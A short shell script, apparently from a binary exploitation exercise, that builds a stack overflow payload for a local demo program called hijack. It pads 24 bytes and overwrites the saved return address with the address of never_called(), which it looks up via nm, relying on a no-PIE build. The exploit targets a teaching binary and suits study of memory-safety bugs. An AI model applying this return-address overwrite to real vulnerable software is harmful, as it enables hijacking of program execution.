#!/bin/sh
# Builds the input for ./hijack: 16 bytes of buf + 8 bytes of saved rbp,
# then the address of never_called() in little-endian order.
# The address comes from the symbol table (nm), which works because
# hijack is built with -no-pie (no ASLR for the code).
addr=$(nm "${1:-./hijack}" | awk '/ never_called$/ {print $1}')
python3 -c "import sys; sys.stdout.buffer.write(b'A'*24 + int('$addr',16).to_bytes(8,'little'))"
